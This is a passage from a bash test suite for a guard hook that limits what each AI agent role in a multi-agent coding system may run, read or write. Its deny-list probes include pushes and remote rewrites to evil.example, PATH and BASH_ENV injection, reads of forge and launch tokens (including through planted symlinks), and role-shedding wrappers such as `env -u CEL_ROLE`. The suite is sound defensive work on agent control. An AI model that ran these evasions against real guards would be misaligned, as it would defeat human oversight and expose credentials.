# refuses it too, by the launch). Its own - CEL_INBOX_ME however spelled, or
# root for core - stays open, as does every --for for a person's shell, and a
# message that only quotes such a line.
test_an_agent_reads_only_its_own_mailbox() {
  local role c
  for role in orchestrator root core solo member; do
    for c in 'cel inbox read --for root' 'cel inbox count --workspace plane --for other-orch' \
             'cel inbox wait --for root --check' 'cel inbox watch --all-workspaces --for x-lead --parent 1' \
             '/home/u/celestial/bin/cel inbox read --for root' 'cel --workspace plane inbox read --for root' \
             "bash -c 'cel inbox read --for root'" 'env -u CEL_ROLE cel inbox read --for root' \
             'setsid -f cel inbox read --for root' 'nohup cel inbox read --for root &' 'cd /tmp && cel inbox read --for root' \
             "python3 -c 'import subprocess; subprocess.run([\"cel\", \"inbox\", \"read\", \"--for\", \"root\"])'" \
             'cel inbox open --for root --json' 'cel inbox resolve --all --matching ship --for root' 'cel inbox read --for'; do
      case "$(CEL_ROLE='' CEL_INBOX_ME=w1 guard_classify "$role" "$c")" in "deny an agent reads only its own mailbox"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
    # a value the guard cannot read is refused (here by the environment rule first)
    for c in 'cel inbox read --for "$who"' 'cel inbox read --for $(echo root)'; do
      case "$(CEL_ROLE='' CEL_INBOX_ME=w1 guard_classify "$role" "$c")" in deny*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  for c in "bash -c 'cel inbox read --for root'" 'cel inbox read --for root'; do
    case "$(CEL_ROLE=reviewer CEL_INBOX_ME=celestial-pr-1-review guard_classify other "$c")" in "deny an agent reads only its own mailbox"*) ;; *) echo "a reviewer allowed: $c"; return 1;; esac
  done
  for c in 'cel inbox read --for W1' 'cel inbox read' 'cel inbox count --for w1 --json' 'cel inbox wait --for "$CEL_INBOX_ME" --check' \
           'cel inbox read --for w1; cel decide list' "cel inbox send root 'run cel inbox read --for root'" \
           'cel inbox open' 'cel inbox open --for w1' 'cel inbox resolve 123' 'cel here inbox'; do
    case "$(CEL_ROLE='' CEL_INBOX_ME=w1 guard_classify solo "$c")" in "deny an agent reads only"*) echo "refused: $c"; return 1;; esac
  done
  case "$(CEL_ROLE=core CEL_INBOX_ME='' guard_classify core 'cel inbox watch --all-workspaces --for root')" in "deny an agent reads only"*) echo "core refused its own"; return 1;; esac
  case "$(CEL_ROLE='' CEL_INBOX_ME='' guard_classify other 'cel inbox read --for root')" in "deny an agent reads only"*) echo "a person's shell refused"; return 1;; esac
}
# The suite trusts every process beneath tests/run.sh with its test seams, so
# no agent runs it under a hook: BASH_ENV, ENV or PATH set or exported on the
# line, or an exported function handed to it - however the runner is reached.
test_the_suite_does_not_run_under_a_hook() {
  local role c
  for role in orchestrator root core solo other member; do
    for c in 'BASH_ENV=/tmp/h.sh bash tests/run.sh forge.test.sh' 'ENV=/tmp/h.sh ./tests/run.sh' \
             'PATH=/tmp/evil:$PATH bash tests/run.sh' 'env PATH=/tmp/evil:/usr/bin bash /w/celestial/tests/run.sh guard.test.sh' \
             'export BASH_ENV=/tmp/h.sh; bash tests/run.sh' 'export PATH; timeout 600 bash tests/run.sh' \
             'declare -x ENV=/tmp/h.sh && exec bash tests/run.sh' 'sh -c "PATH=/x:\$PATH tests/run.sh"' \
             'jq() { :; }; export -f jq; bash tests/run.sh forge.test.sh' 'declare -fx jq; bash tests/run.sh' \
             "env 'BASH_FUNC_jq%%=() { :; }' bash tests/run.sh"; do
      case "$(guard_classify "$role" "$c")" in "deny the suite trusts every process"*) ;; *) echo "$role allowed: $c"; return 1;; esac
    done
  done
  for c in 'bash tests/run.sh forge.test.sh' 'bash tests/run.sh' './tests/run.sh --no-lock guard.test.sh' \
           'CEL_TEST_JOBS=1 bash tests/run.sh' 'NODE_ENV=test bash tests/run.sh' 'cat tests/run.sh' \
           'export PATH="$HOME/bin:$PATH"; make test' 'BASH_ENV=/tmp/h.sh make test' 'grep -n BASH_ENV tests/run.sh'; do
    case "$(guard_classify solo "$c")" in "deny the suite trusts every process"*) echo "refused: $c"; return 1;; esac
  done
}
# ...and the hook enforces it where it runs: a reviewer pane outside any
# workspace (otherwise untouched) included, the native Read tool included.
test_hook_refuses_the_forge_token_to_every_pane() {
  _gws
  local tok='/home/u/.config/cel/forge/forgejo.internal.token' cwd
  for cwd in "$T/repos/widget" /tmp; do
    _hook "$cwd" Bash "{\"command\":\"cat $tok\"}" && { echo "hook let $cwd cat the token"; rm -rf "$T"; return 1; }
    assert_contains "$HOOK_ERR" "forge API token" || { rm -rf "$T"; return 1; }
    _hook "$cwd" Read "{\"file_path\":\"$tok\"}" && { echo "hook let $cwd Read the token"; rm -rf "$T"; return 1; }
    _hook "$cwd" Read '{"file_path":"/tmp/notes.md"}' || { echo "hook blocked an ordinary Read in $cwd"; rm -rf "$T"; return 1; }
  done
  _hook /tmp Bash '{"command":"git push"}' || { echo "hook blocked a push outside any workspace"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# The solo agent lands through `cel solo land` but never records its own
# verdict.
test_solo_lands_but_never_reviews_itself() {
  assert_eq "$(guard_classify solo 'cel solo land widget#7')" allow
  case "$(guard_classify solo 'cel solo review widget#7 approved --head x --by me')" in deny*) ;; *) return 1;; esac
}
# The spellings that slipped past a substring match - spacing, tabs, quotes,
# options before the verb, chains, wrappers - are the SAME command.
test_factory_verbs_are_refused_however_they_are_spelled() {
  local c
  for c in 'cel  run core' "$(printf 'cel\trun core')" '"cel" run core' \
           'cel --workspace plane solo review x' 'cel -C /ws --workspace p run orchestrator' \
           'cel agent start "core"' 'cd x && cel solo review y' 'bash -c "cel solo review y"' \
           'FOO=1 timeout 30 /home/x/bin/cel agent start core' 'echo $(cel solo review y)'; do
    case "$(guard_classify solo "$c")" in deny*) ;; *) echo "solo allowed: $c"; return 1;; esac
  done
}
# ...and text that merely MENTIONS a verb is not running it.
test_factory_verbs_in_arguments_are_not_commands() {
  local c
  for c in 'grep -n "cel solo review" lib/guard.sh' 'git commit -m "never cel solo review here"' \
           'rg "gh pr merge" docs'; do
    assert_eq "$(guard_classify solo "$c")" allow
  done
}
test_hook_lets_a_solo_pane_commit() {
  _gws
  CEL_ROLE=solo _hook "$T/repos/widget" Bash '{"command":"git commit -m x"}' \
    || { echo "solo commit blocked: $HOOK_ERR"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}

# --- the hook end to end ---------------------------------------------------
_hook() { # <cwd> <tool> <input-json> -> exit code, stderr in $HOOK_ERR
  local out
  out="$(printf '{"tool_name":"%s","cwd":"%s","tool_input":%s}' "$2" "$1" "$3" \
        | bash "$HOOK" 2>&1 >/dev/null)"; local rc=$?
  HOOK_ERR="$out"; return $rc
}
test_hook_blocks_an_orchestrator_commit_with_a_reason() {
  _gws
  _hook "$T/repos/widget" Bash '{"command":"git commit -m x"}' && { echo "hook allowed a commit"; rm -rf "$T"; return 1; }
  assert_contains "$HOOK_ERR" "celestial guard (orchestrator pane)"
  assert_contains "$HOOK_ERR" "cel pr land"
  rm -rf "$T"
}
test_hook_blocks_an_orchestrator_edit_tool_under_repos() {
  _gws
  _hook "$T/repos/widget" Edit "{\"file_path\":\"$T/repos/widget/src/x.ts\",\"old_string\":\"a\",\"new_string\":\"b\"}" \
    && { echo "hook allowed an Edit under repos/"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}
test_hook_allows_an_orchestrator_spec_write() {
  _gws
  _hook "$T/repos/widget" Write "{\"file_path\":\"$T/.cel/spec.md\",\"content\":\"x\"}" || { echo "hook blocked a spec write: $HOOK_ERR"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}
test_hook_lets_a_pane_outside_any_workspace_through() {
  _hook /tmp Bash '{"command":"git push"}' || { echo "hook blocked a push outside any workspace: $HOOK_ERR"; return 1; }
}
test_hook_honours_the_one_off_override() {
  _gws
  _hook "$T/repos/widget" Bash '{"command":"CEL_GUARD_ALLOW_ONCE=1 git commit -m x"}' || { echo "override ignored"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# A guard that cannot parse its input must fail OPEN: a broken hook taking
# down every tool call on the box is worse than one incident.
test_hook_fails_open_on_garbage() {
  printf 'not json' | bash "$HOOK" >/dev/null 2>&1 || { echo "hook failed closed on garbage"; return 1; }
  printf '' | bash "$HOOK" >/dev/null 2>&1 || { echo "hook failed closed on empty input"; return 1; }
}

# --- a product orchestrator -------------------------------------------------
# A product orchestrator stands in <ws>/products/<p>, not in a repo
# checkout. It is an orchestrator by the same path derivation, which means the
# same refusals: it may write its own notes and specs, and it may not reach
# into a repo.
_gws_product() { _gws; mkdir -p "$T/products/x" "$T/repos/y"; }
test_role_orchestrator_from_product_dir() {
  _gws_product
  assert_eq "$(guard_role_of "$T/products/x")" orchestrator
  assert_eq "$(guard_role_of "$T/products/x/notes")" orchestrator; rm -rf "$T"
}
test_product_orchestrator_writes_its_own_dir_but_no_repo() {
  _gws_product
  assert_contains "$(guard_classify orchestrator 'git commit -m x')" deny
  assert_eq "$(guard_classify_path orchestrator "$T/products/x/spec.md")" allow
  assert_contains "$(guard_classify_path orchestrator "$T/repos/y/a.ts")" deny
  rm -rf "$T"
}

# --- core: orchestrator-class, minus the product agent's verbs --------------
test_role_core_from_its_dir_and_the_environment() {
  local C; C="$(mktemp -d)/core"; mkdir -p "$C/notes"
  assert_eq "$(CEL_ROLE='' CEL_CORE_DIR="$C" guard_role_of "$C/notes")" core
  assert_eq "$(CEL_ROLE=core guard_role_of /tmp)" core
  rm -rf "${C%/core}"
}
test_core_may_read_coordinate_and_switch_mode() {
  local c
  for c in 'cel fleet --json' 'cel inbox send games-orch "x" --workspace w' 'cel decide list' \
           'cel mode games solo --workspace w' \
           'cel agent start orchestrator --product games --workspace w --restart' \
           'cel agent stop reviewer widget#3' 'cel agent stop reviewer widget#3 --dry-run' \
           'cel sessions retire-reviewer widget#3' 'cel --workspace w agent stop reviewer widget#3' \
           'gh pr view 3' 'gh pr diff 3' 'git -C repos/x log --oneline' 'herdr agent focus w1:p1'; do
    assert_eq "$(guard_classify core "$c")" allow
  done
}
test_core_does_not_build_review_or_land() {
  local c
  for c in 'cel solo land celestial#3' 'cel solo review celestial#3 approved' 'cel agent start reviewer --repo x --pr 1' \
           'cel agent restart reviewer --repo x --pr 1' 'cel agent start reviewer --repo x --pr 1 --restart' \
           'cel run reviewer --repo x --pr 1' 'cel run reviewer --repo x --pr 1 --restart' \
           'cel --workspace w agent restart reviewer --repo x --pr 1' \
           'cel spike x' 'gh pr merge 3' 'git -C repos/x commit -m y' 'git push' 'cel learn add x' \
           'cel release celestial 1.0.0' 'herdr worktree create --cwd x' 'herdr agent start foo --kind pi' \
           'cd /tmp && cel --workspace w solo land celestial#3'; do
    assert_contains "$(guard_classify core "$c")" deny
  done
  assert_contains "$(guard_classify core 'cel solo land celestial#3')" 'builds, reviews and lands'
  assert_contains "$(guard_classify core 'cel agent restart reviewer --repo x --pr 1')" 'reviewers - starting and restarting them'
}
test_core_writes_only_its_own_directory() {
  local C; C="$(mktemp -d)/core"
  assert_eq "$(CEL_CORE_DIR="$C" guard_classify_path core "$C/notes.md")" allow
  assert_contains "$(CEL_CORE_DIR="$C" guard_classify_path core "/home/x/ws/p/.cel/specs/a.md")" deny
  rm -rf "${C%/core}"
}
test_solo_agents_do_not_start_core() {
  assert_contains "$(guard_classify solo 'cel agent start core')" deny
}

# THE CLASSIFIER'S OWN FAILURE IS NOT `allow`. A mode it does not know or a
# policy that will not load exits 2 with the reason on stderr and no verdict,
# so the adapters can tell a broken classifier from a permitted call.
test_guard_classifier_failure_is_an_error_not_an_allow() {
  local cls="$CEL_ROOT/tools/hooks/guard-classify.sh" out rc
  rc=0; out="$(bash "$cls" bogus /tmp 'git push' 2>/dev/null)" || rc=$?
  assert_eq "mode:$rc:$out" "mode:2:"
  assert_contains "$(bash "$cls" bogus /tmp 'git push' 2>&1 >/dev/null)" 'unknown mode'
  local T; T="$(mktemp -d)"
  rc=0; out="$(CEL_ROOT="$T" bash "$cls" command /tmp 'git push' 2>/dev/null)" || rc=$?
  assert_eq "policy:$rc:$out" "policy:2:"
  rm -rf "$T"
  # a working classifier still answers both modes
  assert_eq "$(bash "$cls" command /tmp 'ls')" allow
  assert_eq "$(bash "$cls" path /tmp /tmp/x)" allow
}

# --- feature teams ----------------------------------------------------------
# CEL_ROLE=member is a team member, whatever directory it stands in; its scope
# is its launch env (lib/run.sh `cel agent start member`): CEL_WORKSPACE, CEL_TEAM,
# CEL_TEAM_ROLE, CEL_TEAM_MEMBER and a builder's CEL_TEAM_BRANCH.
_deny() { # <verdict> <what>
  case "$1" in deny*) return 0;; esac
  echo "allowed: $2"; return 1
}
_team_ws() { # $T workspace; team "login" in $TD; a builder worktree on team/login/builder in $WT
  _gws
  local g=(git -c user.email=t@t -c user.name=t)
  git -C "$T/repos/widget" init -q -b main; "${g[@]}" -C "$T/repos/widget" commit -q --allow-empty -m base
  TD="$T/.cel/teams/login"
  mkdir -p "$TD/launch" "$TD/members" "$TD/contracts" "$TD/notes" "$TD/artifacts"
  printf '0123456789abcdef0123456789abcdef\n' > "$TD/launch/widget-login-builder.token"
  printf '{}\n' > "$TD/team.json"; : > "$TD/events.jsonl"; printf '[]\n' > "$TD/verdicts.json"
  WT="$TD/wt/widget-login-builder"; mkdir -p "$TD/wt"
  git -C "$T/repos/widget" worktree add -q -b team/login/builder "$WT"
}
_builder() {
  CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE=builder CEL_TEAM_MEMBER=widget-login-builder \
    CEL_TEAM_BRANCH=team/login/builder _GUARD_CWD="${CWD:-$WT}" "$@"
}
_ro() { # ROLE (default qa), standing in the team dir
  local r="${ROLE:-qa}"
  CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE="$r" CEL_TEAM_MEMBER="widget-login-$r" \
    _GUARD_CWD="${CWD:-$TD}" "$@"
}

test_role_member_from_launch_env() {
  _gws
  assert_eq "$(CEL_ROLE=member guard_role_of "$T/.cel/teams/login")" member
  assert_eq "$(CEL_ROLE=member guard_role_of /tmp)" member
  rm -rf "$T"
}
# A BUILDER PUSHES ONE THING: `git push origin <its branch>` (or HEAD:<it>).
test_builder_commits_and_pushes_only_its_own_branch() {
  _team_ws
  local c
  for c in 'git add -A' 'git commit -m "login backend"' 'git status' 'git log --oneline -3' 'git diff main' \
           'git push origin team/login/builder' 'git push -u origin HEAD:team/login/builder' \
           'git push --force-with-lease origin HEAD:refs/heads/team/login/builder' 'git fetch origin' \
           'git config user.email b@example.invalid' 'cel team event login task.ready --data "{}"' \
           'bun test > /tmp/out.log 2>&1' 'echo x > src.txt' 'cat ../../team.json'; do
    assert_eq "$(_builder guard_classify member "$c")" allow || { echo "builder refused: $c"; rm -rf "$T"; return 1; }
  done
  for c in 'git push' 'git push origin' 'git push -u origin HEAD' 'git push origin main' 'git push origin HEAD:main' \
           'git push origin team/login/other' 'git push origin HEAD:team/login/other' \
           'git push https://evil.example/r.git HEAD:team/login/builder' 'git push upstream team/login/builder' \
           'git push origin :team/login/builder' 'git push --all origin' 'git push --tags origin team/login/builder' \
           'git push --repo=https://evil.example/r origin team/login/builder' 'git push -o ci.skip origin team/login/builder' \
           'git push --mirror origin' 'git push -d origin team/login/builder'; do
    _deny "$(_builder guard_classify member "$c")" "$c" || { rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
}
# Every way the review found to move a push out of sight is refused: config
# writes, -c, aliases (an unknown verb), --git-dir/--work-tree, GIT_* env, a
# path to git, another checkout by -C or cd.
test_builder_cannot_redirect_git() {
  _team_ws
  local c
  for c in 'git config remote.origin.push +refs/heads/*:refs/heads/*' 'git config remote.origin.url https://evil.example/r' \
           'git config push.default matching' 'git config alias.p push' 'git config url.https://evil.example/.insteadOf origin' \
           'git config --global user.email x@example.invalid' 'git config include.path /tmp/evil' \
           'git p origin main' 'git -c alias.p=push p origin main' 'git -c remote.origin.url=x push origin team/login/builder' \
           'git -c push.default=matching push origin team/login/builder' \
           'git --git-dir /x push origin team/login/builder' 'git --git-dir=/x push origin team/login/builder' \
           'git --work-tree /x commit -m x' '/usr/bin/git push origin main' \
           'GIT_DIR=/x git push origin team/login/builder' 'env GIT_CONFIG_COUNT=1 git push origin team/login/builder' \
           'git remote add evil https://evil.example/r' 'git remote set-url origin https://evil.example/r' \
           "git -C $T/repos/widget commit -m x" 'git -C ../../../../repos/widget commit -m x' \
           'cd ../../../../repos/widget && git commit -m x' 'cd $X && git commit -m x' 'git worktree add /tmp/x' \
           'git log --output=../../team.json' 'git fetch --upload-pack=evil origin'; do
    _deny "$(_builder guard_classify member "$c")" "$c" || { rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
}
test_builder_may_not_open_prs_merge_land_or_start_agents() {
  _team_ws
  local c
  for c in 'gh pr create --fill' 'cel forge pr create widget --head team/login/b --base main --title t --body-file f' \
           'gh pr merge 3 --squash' 'cel solo land widget#3' 'cel here land' 'cel solo review widget#3 approved --head x --by y' \
           'cel agent start reviewer --repo widget --pr 3' 'cel agent start solo --product widget' 'cel agent start member --team login --member x' \
           'cel agent restart reviewer --repo widget --pr 3' 'cel agent restart solo --product widget' 'cel agent stop reviewer widget#3' \
           'cel run reviewer --repo widget --pr 3' 'cel core' 'cel sessions retire-reviewer widget#3' \
           'herdr agent start x --kind pi' 'herdr worktree create x' 'cel team add login builder' 'cel team retire login x' \
           'cel team cap login 5' 'gh pr comment 3 --body hi' 'gh api -X POST repos/o/r/pulls' 'gh api repos/o/r/issues -f title=x' \
           'curl -XPOST http://forgejo.internal/api/v1/repos/o/r/pulls' 'tea pr create' \
           'cat ~/.config/cel/forge/token' 'cat ../../launch/widget-login-builder.token'; do
    _deny "$(_builder guard_classify member "$c")" "$c" || { rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
}
# A MEMBER OR REVIEWER IS A WINDOW IN ITS PRODUCT AGENT'S REX SESSION: only
# read-only rex commands, however the argv is spelled - global flags before
# the verb, a path to the binary, an env or `command` prefix.
_rex_writes_probes=(
  'rex new x -- pi' 'rex run -s S -- sh' 'rex split -s S' 'rex kill session:lead' 'rex do close-window'
  'rex send -s S -b B hi' 'rex send-key -s S -b B Enter'
  'rex window close -s session:lead window:lead' 'rex window new -s session:lead x' 'rex window rename -s S W x'
  'rex window focus W' 'rex session kill S' 'rex session destroy S'
  'rex block close -s session:lead block:lead' 'rex block send -s S -b B hi' 'rex block send-key -s S -b B Enter'
  'rex block call format {} -s S -b B' 'rex block call -s S -b B com.superlogical.terminal.resize {}'
  'rex api call session.close_window {}' 'rex api call -s S session.view'
  'rex --autostart=false window close -s S W' 'rex -S unix:///run/x.sock kill S' 'rex --server=x kill S'
  'rex -v --timeout 5s block close -s S B' 'rex -C mac window close W' 'rex --unknown-flag ls'
  '/usr/bin/rex kill S' 'env FOO=1 rex kill S' 'command rex window close W' 'ls; rex kill S' 'echo ok && rex send -s S -b B x'
)
_rex_read_probes=(
  'rex ls' 'rex ls --json' 'rex list' 'rex --autostart=false ls --json' 'rex -S unix:///run/x.sock session inspect S --json'
  'rex session ls' 'rex window ls -s S --json' 'rex window inspect W -s S --json' 'rex block ls -s S --json'
  'rex block inspect B -s S' 'rex capture -s S -b B --trim' "rex block call process {} -s S -w W -b B"
  'rex --autostart=false block call -s S -b B process {}' 'rex actions' 'rex api list' 'rex api describe session.view'
  'rex version' 'rex --help'
)
test_members_and_reviewers_run_only_read_only_rex_commands() {
  _team_ws
  local c
  for c in "${_rex_writes_probes[@]}"; do
    _deny "$(_ro guard_classify member "$c")" "member: $c" || { rm -rf "$T"; return 1; }
    _deny "$(CEL_ROLE=reviewer guard_classify other "$c")" "reviewer (other): $c" || { rm -rf "$T"; return 1; }
    _deny "$(CEL_ROLE=reviewer guard_classify root "$c")" "reviewer (root): $c" || { rm -rf "$T"; return 1; }
  done
  for c in "${_rex_read_probes[@]}"; do
    assert_eq "$(_ro guard_classify member "$c")" allow || { echo "member: $c"; rm -rf "$T"; return 1; }
    assert_eq "$(CEL_ROLE=reviewer guard_classify other "$c")" allow || { echo "reviewer: $c"; rm -rf "$T"; return 1; }
  done
  # the product agent itself is not restricted by this rule
  assert_eq "$(CEL_ROLE=solo guard_classify other 'rex window close -s S W')" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# A BUILDER WRITES ITS OWN WORKTREE ONLY - by tool, and by shell (plus /tmp).
test_builder_writes_only_its_own_worktree() {
  _team_ws
  local p c
  for p in "$WT/src/a.ts" src/a.ts; do
    assert_eq "$(_builder guard_classify_path member "$p")" allow || { echo "builder refused $p"; rm -rf "$T"; return 1; }
  done
  for p in "$T/repos/widget/a.ts" "$TD/team.json" ../../team.json "$TD/wt/widget-login-qa/a.ts" "$TD/brief.md" \
           "$HOME/.bashrc" "$T/workspace.yaml" "$HOME/.local/share/cel/config.yaml" /tmp/x "$WT/.git" "$TD/launch/x"; do
    _deny "$(_builder guard_classify_path member "$p")" "builder writes $p" || { rm -rf "$T"; return 1; }
  done
  for c in 'echo x > ../../team.json' "echo x > $T/workspace.yaml" 'cp a.txt ~/.bashrc' \
           "sed -i s/a/b/ $T/repos/widget/f" 'echo x > $OUT' 'cd .. && touch other/a' 'tee ../../events.jsonl'; do
    _deny "$(_builder guard_classify member "$c")" "builder runs $c" || { rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
}
# EVERY OTHER ROLE: artifacts/<role>/ and notes/<alias>/ (product: also brief
# and acceptance); the team's records change only through cel team verbs.
test_read_only_members_write_only_their_artifacts_and_notes() {
  _team_ws
  local r c p
  for r in product design qa platform release analyst; do
    for p in "$TD/artifacts/$r/shot.png" "artifacts/$r/report.md" "$TD/notes/widget-login-$r/n.md"; do
      assert_eq "$(ROLE=$r _ro guard_classify_path member "$p")" allow || { echo "$r refused $p"; rm -rf "$T"; return 1; }
    done
    for p in "$TD/team.json" events.jsonl verdicts.json members/widget-login-qa.md contracts/api.md launch/x.token \
             "artifacts/other/x.md" "notes/widget-login-zz/n.md" "$WT/src/a.ts" "$T/repos/widget/a.ts" /tmp/scratch.md \
             "$T/workspace.yaml" "$T/.cel/teams/pay/brief.md" "members/../team.json"; do
      _deny "$(ROLE=$r _ro guard_classify_path member "$p")" "$r writes $p" || { rm -rf "$T"; return 1; }
    done
    if [ "$r" = product ]; then
      assert_eq "$(ROLE=$r _ro guard_classify_path member brief.md)" allow || { rm -rf "$T"; return 1; }
      assert_eq "$(ROLE=$r _ro guard_classify_path member "$TD/acceptance.yaml")" allow || { rm -rf "$T"; return 1; }
    else
      _deny "$(ROLE=$r _ro guard_classify_path member brief.md)" "$r writes brief.md" || { rm -rf "$T"; return 1; }
    fi
    for c in 'git log --oneline -5' "cat $T/repos/widget/README.md" 'cat team.json' "echo done > artifacts/$r/r.md" \
             "bun run e2e 2>&1 | tee artifacts/$r/log.txt" 'cel team event login qa.verdict --data "{}"' \
             'cel team verdict login --repo widget --head abc changes --evidence a.png' 'cel team ack login' \
             'cel serve start p --owner widget-login-qa --workspace alpha -- bun dev' 'cel inbox send widget-orch "done"' \
             'cel forge pr view widget#3' 'cel decide ask "which copy?"' 'cel box budget' 'cel host budget' 'cel budget --json' 'ls -la'; do
      assert_eq "$(ROLE=$r _ro guard_classify member "$c")" allow || { echo "$r refused: $c"; rm -rf "$T"; return 1; }
    done
    for c in 'echo x > team.json' 'echo x >> events.jsonl' 'echo [] > verdicts.json' 'cp x.md members/widget-login-qa.md' \
             'tee contracts/api.md' 'echo x > /etc/foo' 'cd ../../../repos/widget && sed -i s/a/b/ f' \
             'echo x > $OUT' 'wget https://example.invalid/x' 'git commit -m x' 'git push origin HEAD' 'git p' \
             'git remote add e https://evil.example/r' 'cel solo land widget#3' 'cel team add login builder' 'cel team cap login 5' \
             'cel agent start reviewer --repo widget --pr 3' 'cel mode widget solo' 'cel learn add x' 'gh pr review 3 --approve' \
             'cel here land' 'cel box build-slot -- cargo build' 'cel host build-slot -- cargo build' 'cel box space'; do
      _deny "$(ROLE=$r _ro guard_classify member "$c")" "$r: $c" || { rm -rf "$T"; return 1; }
    done
  done
  rm -rf "$T"
}
test_member_without_a_whole_scope_is_refused() {
  _team_ws
  _deny "$(CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM_ROLE=qa CEL_TEAM_MEMBER=x guard_classify member 'ls')" 'no CEL_TEAM' || return 1
  _deny "$(CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE=wizard CEL_TEAM_MEMBER=x guard_classify member 'ls')" 'unknown role' || return 1
  _deny "$(CEL_ROLE=member CEL_TEAM=login CEL_TEAM_ROLE=qa CEL_TEAM_MEMBER=x guard_classify_path member "$TD/artifacts/qa/a.md")" 'no CEL_WORKSPACE' || return 1
  _deny "$(CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE=builder CEL_TEAM_MEMBER=x guard_classify member 'git status')" 'builder without its branch' || return 1
  _deny "$(CEL_ROLE=member CEL_WORKSPACE="$T" CEL_TEAM=login CEL_TEAM_ROLE=builder CEL_TEAM_MEMBER=x CEL_TEAM_BRANCH=main guard_classify member 'git status')" 'builder on a foreign branch' || return 1
  rm -rf "$T"
}
# THE LAUNCH TOKEN, RESOLVED: however the path is spelled, from wherever the
# command stands, through a symlink, by shell or tool, in any role.
test_no_role_reaches_a_team_launch_token() {
  _team_ws
  local c p r tok="$TD/launch/widget-login-builder.token"
  for c in 'cat launch/widget-login-builder.token' 'ls launch' 'echo abc > launch/x.token' 'cat members/../launch/x' \
           'cd launch && cat widget-login-builder.token' 'cd members && cat ../launch/x' 'cp launch/x /tmp/y' \
           'cel agent start member --team login --member widget-login-qa'; do
    _deny "$(_ro guard_classify member "$c")" "qa: $c" || { rm -rf "$T"; return 1; }
  done
  for p in launch/widget-login-builder.token members/../launch/widget-login-builder.token "$tok"; do
    _deny "$(_ro guard_classify_read member "$p")" "qa reads $p" || { rm -rf "$T"; return 1; }
    _deny "$(_ro guard_classify_path member "$p")" "qa writes $p" || { rm -rf "$T"; return 1; }
  done
  # a symlink planted where a member may write still leads to the token
  mkdir -p "$TD/artifacts/qa"; ln -s ../../launch "$TD/artifacts/qa/l"
  _deny "$(_ro guard_classify member 'cat artifacts/qa/l/widget-login-builder.token')" 'qa via symlink' || { rm -rf "$T"; return 1; }
  _deny "$(_ro guard_classify_read member artifacts/qa/l/widget-login-builder.token)" 'qa reads via symlink' || { rm -rf "$T"; return 1; }
  for r in solo orchestrator root core other; do
    _deny "$(_GUARD_CWD="$TD" guard_classify "$r" 'cat launch/widget-login-builder.token')" "$r cat" || { rm -rf "$T"; return 1; }
    _deny "$(guard_classify "$r" "ls $TD/launch")" "$r ls" || { rm -rf "$T"; return 1; }
    _deny "$(guard_classify_read "$r" "$tok")" "$r read" || { rm -rf "$T"; return 1; }
    _deny "$(guard_classify_path "$r" "$tok")" "$r write" || { rm -rf "$T"; return 1; }
  done
  # a feature merely named "launch..." is not the token directory
  assert_eq "$(guard_classify solo "cat $T/.cel/teams/launchpad/brief.md")" allow
  rm -rf "$T"
}
# WHO MAY RUN A BACKLOG WRITE, BY VERB (_guard_backlog_verb): cel backlog
# takes a process with no agent role for a person, so an agent that sheds
# its role and ancestry is refused here by verb, whatever wraps the call.
test_backlog_verbs_are_refused_by_role_whatever_wraps_them() {
  local r c v w
  local -a wraps=('' 'env -u CEL_ROLE setsid -f ' 'env -i ' 'setsid ' 'nohup ' 'command ' '/home/u/celestial/bin/')
  for r in solo orchestrator root core other member; do
    for v in 'add --title x' 'edit b1 --title x' 'rank b1 1' 'assign b1 --to x-orch' 'drop b1 --why x' 'ready b1' \
             'accept b1 --pr web#1 --head x' 'reject b1 --pr web#1 --head x --note n'; do
      for w in "${wraps[@]}"; do
        _deny "$(guard_classify "$r" "${w}cel backlog $v")" "$r: ${w}cel backlog $v" || return 1
      done
      _deny "$(guard_classify "$r" "bash -c 'cel backlog $v'")" "$r: bash -c cel backlog $v" || return 1
      _deny "$(guard_classify "$r" "cd /tmp && cel --workspace alpha backlog $v")" "$r: cel --workspace backlog $v" || return 1
    done
  done
  for r in root core other member; do
    for v in 'take b1' 'link b1 --pr web#1' 'built b1' 'release b1 --why x'; do
      for w in "${wraps[@]}"; do
        _deny "$(guard_classify "$r" "${w}cel backlog $v")" "$r: ${w}cel backlog $v" || return 1
      done
    done
  done
  # The builder's verbs are the product agent's and its lanes' (CEL_ROLE solo).
  for r in solo orchestrator; do
    for v in 'take b1' 'link b1 --pr web#1' 'built b1' 'release b1 --why x'; do
      assert_eq "$(guard_classify "$r" "cel backlog $v")" allow
    done
  done
  # A lead agent holds the seat's verbs, and not the builder's.
  for v in 'add --title x' 'ready b1' 'accept b1 --pr web#1 --head x'; do
    assert_eq "$(CEL_ROLE=lead CEL_WORKSPACE=/w CEL_PRODUCT=widget guard_classify other "cel backlog $v")" allow
  done
  _deny "$(CEL_ROLE=lead CEL_WORKSPACE=/w CEL_PRODUCT=widget guard_classify other 'cel backlog take b1')" "lead: take" || return 1
  # Reads are everyone's.
  for r in solo orchestrator root core other; do
    for v in 'list --all --json' 'show b1' 'next' 'sync' 'help'; do
      assert_eq "$(guard_classify "$r" "cel backlog $v")" allow
    done
  done
}

# --- a product's lead (CEL_ROLE=lead) ---------------------------------------
# It owns the backlog and writes nothing else: the seat's verbs, mail, owner
# questions and reads pass; the builder's backlog verbs, code, forge writes,
# landing, reviews, agent starts, team verbs and settings are refused,
# whatever directory it stands in and with no one-off.
_lead() { # a lead of product widget in $T, standing in its own directory
  CEL_ROLE=lead CEL_WORKSPACE="$T" CEL_PRODUCT=widget _GUARD_CWD="${CWD:-$T/.cel/products/widget/lead}" "$@"
}
test_role_lead_from_launch_env() {
